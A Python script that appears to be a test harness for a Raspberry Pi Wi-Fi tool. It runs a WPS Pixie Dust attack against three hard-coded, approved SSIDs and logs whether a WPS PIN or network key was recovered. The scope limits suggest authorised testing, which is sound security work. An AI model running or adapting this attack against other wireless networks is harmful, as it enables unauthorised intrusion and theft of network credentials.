"""Manual Pi-only live check, restricted to the user's three approved SSIDs."""
import json
import os
from pathlib import Path
import re
import signal
import subprocess
import sys
import threading
import time


APPROVED_SSIDS = ("LDGARMENT_2.4G", "DPN_2G", "DPN_5G")


def main():
    if os.geteuid() != 0 or not Path("/proc/device-tree/model").exists():
        raise SystemExit("Run this manual check as root on the Pi only")
    os.umask(0o077)
    requested = tuple(sys.argv[1:]) or APPROVED_SSIDS
    if any(ssid not in APPROVED_SSIDS for ssid in requested):
        raise SystemExit("SSID outside the approved test list")
    sys.path[:0] = ["/tmp/wifibox-oneshot-fix", "/home/sun/C"]
    import config
    from attack import interface, oneshot_wps, orchestrator, scanner, wps

    config.LOG_FILE = "/tmp/wifibox-oneshot-fix/live.log"
    stop = threading.Event()

    def interrupted(signum, frame):
        stop.set()
        raise KeyboardInterrupt

    signal.signal(signal.SIGTERM, interrupted)
    signal.signal(signal.SIGINT, interrupted)
    service_active = subprocess.run(
        ["systemctl", "is-active", "--quiet", "wifibox"]).returncode == 0
    iface = interface.pick_external()
    if not iface or not oneshot_wps.is_external(iface[0]):
        raise SystemExit("No verified external adapter")
    name = iface[0]
    print("External adapter:", iface, flush=True)
    if service_active:
        subprocess.run(["systemctl", "stop", "wifibox"], check=True, timeout=25)
    try:
        orchestrator._nm_set_managed(name, False)
        if interface.is_in_monitor(name):
            name = wps.to_managed(name, name)
        if not name or not oneshot_wps.is_external(name):
            raise RuntimeError("External managed adapter missing")
        interface.run(["ip", "link", "set", name, "up"])
        nets = scanner.scan(name, duration=15)
        # The SSH link can identify an approved AP missed by the USB scan
        # (e.g. channel 13). Read its association; never operate that radio.
        link = subprocess.run(["iw", "dev", "wlan0", "link"],
                              capture_output=True, text=True, timeout=5).stdout
        ssid_match = re.search(r"SSID: (.+)", link)
        bssid_match = re.search(r"Connected to ([0-9a-f:]+)", link)
        freq_match = re.search(r"freq: (\d+)", link)
        if (ssid_match and bssid_match and freq_match
                and ssid_match.group(1).strip() in APPROVED_SSIDS
                and not any(net.get("essid") == ssid_match.group(1).strip()
                            for net in nets)):
            nets.append({"essid": ssid_match.group(1).strip(),
                         "bssid": bssid_match.group(1),
                         "channel": scanner._freq_to_channel(int(freq_match.group(1))),
                         "signal": None})
        targets = []
        for ssid in requested:
            matches = [net for net in nets if net.get("essid") == ssid]
            if not matches:
                print(json.dumps({"ssid": ssid, "result": "not visible"}), flush=True)
                continue
            target = max(matches, key=lambda net: net.get("signal") or -999)
            targets.append(target)
            print(json.dumps({"ssid": ssid, "bssid": target["bssid"],
                              "signal": target.get("signal"),
                              "channel": target.get("channel"),
                              "wps": target.get("wps")}), flush=True)
        for target in targets:
            assert target["essid"] in APPROVED_SSIDS
            if stop.is_set():
                break
            print("Testing:", target["essid"], "on", name, flush=True)
            log_path = Path(config.LOG_FILE)
            offset = log_path.stat().st_size if log_path.exists() else 0
            result = oneshot_wps.run_pixie(name, target, lambda event: None,
                                           stop, timeout=45)
            with log_path.open() as log:
                log.seek(offset)
                output = log.read()
            print(json.dumps({
                "ssid": target["essid"], "ok": result.get("ok"),
                "pin_found": bool(result.get("pin")),
                "psk_found": bool(result.get("psk")),
                "reason": result.get("reason"), "seconds": round(result["t"], 2),
                "received_nack": "Received WSC NACK" in output,
                "ran_pixiewps": "Running Pixiewps" in output,
                "insufficient_data": "Not enough data" in output,
                "scan_busy": "CTRL-EVENT-SCAN-FAILED" in output,
            }), flush=True)
            time.sleep(2)
    finally:
        if name:
            orchestrator._nm_set_managed(name, True)
        if service_active:
            subprocess.run(["systemctl", "start", "wifibox"], check=True, timeout=25)
        print("wifibox:", subprocess.run(
            ["systemctl", "is-active", "wifibox"], capture_output=True,
            text=True).stdout.strip(), flush=True)


if __name__ == "__main__":
    main()
